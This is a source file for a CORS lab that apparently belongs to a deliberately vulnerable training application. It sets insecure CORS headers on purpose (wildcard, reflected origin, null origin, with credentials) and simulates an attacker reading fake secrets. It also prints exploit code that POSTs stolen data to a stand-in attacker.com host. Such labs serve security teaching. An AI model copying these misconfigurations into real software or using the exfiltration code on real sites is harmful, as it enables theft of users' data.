<?php
// DVPS - CORS Lab
header('Access-Control-Allow-Origin: http://trusted.com');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');
header('Access-Control-Allow-Credentials: true');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    exit(0);
}

$vuln = $_GET['vuln'] ?? 'basic';
$action = $_GET['action'] ?? '';

// Set different CORS headers based on vulnerability type
switch($vuln) {
    case 'wildcard':
        header('Access-Control-Allow-Origin: *');
        break;
    case 'reflect':
        if (isset($_SERVER['HTTP_ORIGIN'])) {
            header('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);
        }
        break;
    case 'credentials':
        header('Access-Control-Allow-Origin: ' . ($_SERVER['HTTP_ORIGIN'] ?? '*'));
        header('Access-Control-Allow-Credentials: true');
        break;
    case 'null':
        header('Access-Control-Allow-Origin: null');
        break;
}

if ($action === 'getdata') {
    $sensitiveData = [
        'userId' => '12345',
        'username' => 'admin',
        'email' => 'admin@trusted.com',
        'apiKey' => 'secret-api-key-123',
        'balance' => 1000
    ];

    header('Content-Type: application/json');
    echo json_encode($sensitiveData);
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>CORS Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🌐 CORS Lab</h1>
        <a href="../index.php">← Back to Client-Side Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> CORS Misconfiguration</h3>
            <p>Current CORS Headers:
                <code id="corsHeaders">Loading...</code>
            </p>
        </div>

        <div>
            <a href="?vuln=basic">Proper CORS</a> |
            <a href="?vuln=wildcard">Wildcard Origin</a> |
            <a href="?vuln=reflect">Origin Reflection</a> |
            <a href="?vuln=credentials">Credentials with Wildcard</a> |
            <a href="?vuln=null">Null Origin</a>
        </div>

        <div class="iframe-container">
            <!-- Trusted Site -->
            <div class="iframe-box">
                <h4>Trusted Site (trusted.com)</h4>
                <button onclick="fetchSensitiveData()">Fetch Sensitive Data</button>
                <div id="trustedResult" style="height: 150px; overflow-y: scroll; border: 1px solid #ccc; padding: 10px; margin: 10px 0;"></div>
            </div>

            <!-- Attacker Site Simulation -->
            <div class="iframe-box">
                <h4>Attacker Site (attacker.com)</h4>
                <button onclick="attackCORS()">Steal Data via CORS</button>
                <div id="attackerResult" style="height: 150px; overflow-y: scroll; border: 1px solid #ccc; padding: 10px; margin: 10px 0;"></div>
            </div>
        </div>

        <script>
            // Display current CORS headers
            fetch('cors.php?action=getdata')
                .then(r => {
                    document.getElementById('corsHeaders').textContent =
                        'Access-Control-Allow-Origin: ' + r.headers.get('Access-Control-Allow-Origin') + '; ' +
                        'Access-Control-Allow-Credentials: ' + r.headers.get('Access-Control-Allow-Credentials');
                });

            // Trusted site fetching data
            function fetchSensitiveData() {
                fetch('cors.php?action=getdata', {
                    credentials: 'include'
                })
                .then(r => r.json())
                .then(data => {
                    document.getElementById('trustedResult').innerHTML =
                        '<strong>Success:</strong><br>' + JSON.stringify(data, null, 2);
                })
                .catch(err => {
                    document.getElementById('trustedResult').innerHTML =
                        '<strong>Error:</strong> ' + err.message;
                });
            }

            // Attacker trying to steal data
            function attackCORS() {
                const attackerResult = document.getElementById('attackerResult');
                attackerResult.innerHTML = 'Attempting to steal data...<br>';

                // Try with different origins
                const origins = [
                    'http://attacker.com',
                    'http://evil.com',
                    'http://trusted.com.evil.com',
                    'null'
                ];

                origins.forEach(origin => {
                    fetch('cors.php?action=getdata', {
                        credentials: 'include',
                        headers: { 'Origin': origin }
                    })
                    .then(r => {
                        if (r.ok) {
                            return r.json().then(data => {
                                attackerResult.innerHTML +=
                                    `<span style="color: red;">SUCCESS with origin ${origin}:</span><br>` +
                                    JSON.stringify(data) + '<br>';
                            });
                        } else {
                            attackerResult.innerHTML +=
                                `<span style="color: orange;">Failed with origin ${origin}</span><br>`;
                        }
                    })
                    .catch(err => {
                        attackerResult.innerHTML +=
                            `<span style="color: gray;">Error with ${origin}: ${err.message}</span><br>`;
                    });
                });
            }

            // Demonstrate CORS exploitation
            function demonstrateExploit() {
                const exploitCode = `
// Exploit for wildcard CORS
fetch('http://dvps-site.com/cors.php?action=getdata')
  .then(r => r.json())
  .then(data => {
    // Send stolen data to attacker server
    fetch('http://attacker.com/steal', {
      method: 'POST',
      body: JSON.stringify(data)
    });
  });

// Exploit for reflected origin
const maliciousOrigin = 'http://attacker.com';
fetch('http://dvps-site.com/cors.php?action=getdata', {
  headers: { 'Origin': maliciousOrigin }
})
.then(r => r.json())
.then(data => console.log('Stolen:', data));

// Exploit with credentials (if allowed)
fetch('http://dvps-site.com/cors.php?action=getdata', {
  credentials: 'include'
})
.then(r => r.json())
.then(data => console.log('Stolen with cookies:', data));
                `;

                document.getElementById('attackerResult').innerHTML =
                    '<strong>Exploit Code:</strong><br>' +
                    '<textarea style="width: 100%; height: 200px; font-family: monospace;">' +
                    exploitCode + '</textarea>';
            }
        </script>

        <button onclick="demonstrateExploit()">Show Exploit Code</button>

        <div class="vuln-type">
            <h4>CORS Misconfigurations:</h4>
            <ul>
                <li><strong>Wildcard Origin:</strong> Access-Control-Allow-Origin: *</li>
                <li><strong>Origin Reflection:</strong> Reflecting any Origin header</li>
                <strong>Null Origin:</strong> Allowing null origin</li>
                <li><strong>Credentials with Wildcard:</strong> Incompatible combination</li>
                <li><strong>Weak Regex Validation:</strong> trusted.com.attacker.com</li>
                <li><strong>Preflight Bypass:</strong> Missing OPTIONS handling</li>
            </ul>

            <h4>Impact:</h4>
            <ul>
                <li>Steal sensitive user data</li>
                <li>Perform actions on user's behalf</li>
                <li>Bypass same-origin policy</li>
                <li>Access internal APIs</li>
            </ul>
        </div>
    </div>
</body>
</html>
